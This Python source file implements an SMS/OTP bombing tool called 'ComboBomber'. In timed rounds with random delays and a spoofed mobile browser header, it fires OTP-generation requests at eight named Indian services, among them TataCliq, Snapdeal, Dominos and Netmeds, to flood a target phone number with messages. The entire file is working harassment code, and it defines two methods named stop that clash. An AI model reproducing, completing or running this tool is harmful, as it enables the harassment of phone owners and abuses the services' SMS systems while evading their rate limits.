import asyncio
import random
import time
import aiohttp

class ComboBomber:
    def __init__(self, accounts: dict):
        self.accounts = accounts
        self.session = None
        self.jobs = {}

    async def start(self):
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10),
            connector=aiohttp.TCPConnector(ssl=False),
        )

    async def stop(self):
        if self.session:
            await self.session.close()

    def _get_headers(self, url):
        return {
            "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json"
        }

    async def _request(self, name, url, payload):
        headers = self._get_headers(url)
        try:
            async with self.session.post(url, json=payload, headers=headers) as r:
                if r.status in (200, 201, 202):
                    print(f"[{name}] SUCCESS: OTP Sent! ({r.status})")
                    return True
                else:
                    print(f"[{name}] BLOCKED: {r.status}")
                    return False
        except Exception as e:
            print(f"[{name}] ERROR: {str(e)}")
            return False

    async def _tatacliq(self, phone):
        return await self._request("TataCliq", "https://api.tatacliq.com/api/v1/customer/otp/generate", {"mobileNumber": phone})

    async def _snapdeal(self, phone):
        return await self._request("Snapdeal", "https://www.snapdeal.com/api/user/sendOtp", {"mobile": phone})

    async def _limeroad(self, phone):
        return await self._request("LimeRoad", "https://www.limeroad.com/api/v1/user/otp", {"phone": phone})

    async def _abhibus(self, phone):
        return await self._request("AbhiBus", "https://api.abhibus.com/v1/otp/send", {"mobile": phone})

    async def _eatsure(self, phone):
        return await self._request("EatSure", "https://www.eatsure.com/api/v1/auth/otp", {"phone": phone})

    async def _dominos(self, phone):
        return await self._request("Dominos", "https://www.dominos.co.in/api/v1/otp", {"phone": phone})

    async def _netmeds(self, phone):
        return await self._request("Netmeds", "https://apiv2.netmeds.com/api/v1/otp", {"mobile": phone})

    async def _firstcry(self, phone):
        return await self._request("FirstCry", "https://www.firstcry.com/api/v1/otp/generate", {"mobile": phone})

    async def fire_round(self, phone: str) -> dict:
        results = {"sms_ok": 0}
        endpoints = [
            ("TataCliq", self._tatacliq),
            ("Snapdeal", self._snapdeal),
            ("LimeRoad", self._limeroad),
            ("AbhiBus", self._abhibus),
            ("EatSure", self._eatsure),
            ("Dominos", self._dominos),
            ("Netmeds", self._netmeds),
            ("FirstCry", self._firstcry),
        ]
        random.shuffle(endpoints)
        
        for name, fn in endpoints:
            try:
                ok = await fn(phone)
                if ok: results["sms_ok"] += 1
            except Exception:
                pass
            await asyncio.sleep(random.uniform(0.5, 1.5))
        return results

    async def bomb_timed(self, phone: str, duration: int, job_id: str, round_gap: float = 5.0, on_tick=None):
        start_time = time.time()
        end_time = start_time + duration
        self.jobs[job_id] = {"phone": phone, "start": start_time, "end": end_time, "duration": duration, "rounds": 0, "sms_total": 0, "stop": False}

        while time.time() < end_time and not self.jobs[job_id]["stop"]:
            result = await self.fire_round(phone)
            self.jobs[job_id]["rounds"] += 1
            self.jobs[job_id]["sms_total"] += result["sms_ok"]

            if on_tick:
                remaining = int(end_time - time.time())
                await on_tick(self.jobs[job_id], remaining, result)

            sleep_until = min(time.time() + round_gap + random.uniform(1.0, 3.0), end_time)
            while time.time() < sleep_until:
                if self.jobs[job_id]["stop"]: break
                await asyncio.sleep(0.5)

        final = self.jobs.pop(job_id)
        return {"rounds": final["rounds"], "voice_calls": 0, "sms_otps": final["sms_total"], "duration_actual": int(time.time() - start_time)}

    def stop(self, job_id):
        if job_id in self.jobs:
            self.jobs[job_id]["stop"] = True
            return True
        return False

    def status(self, job_id):
        j = self.jobs.get(job_id)
        if not j: return None
        return {"rounds": j["rounds"], "voice_total": 0, "sms_total": j["sms_total"], "remaining": max(0, int(j["end"] - time.time())), "elapsed": int(time.time() - j["start"]), "duration": j["duration"]}
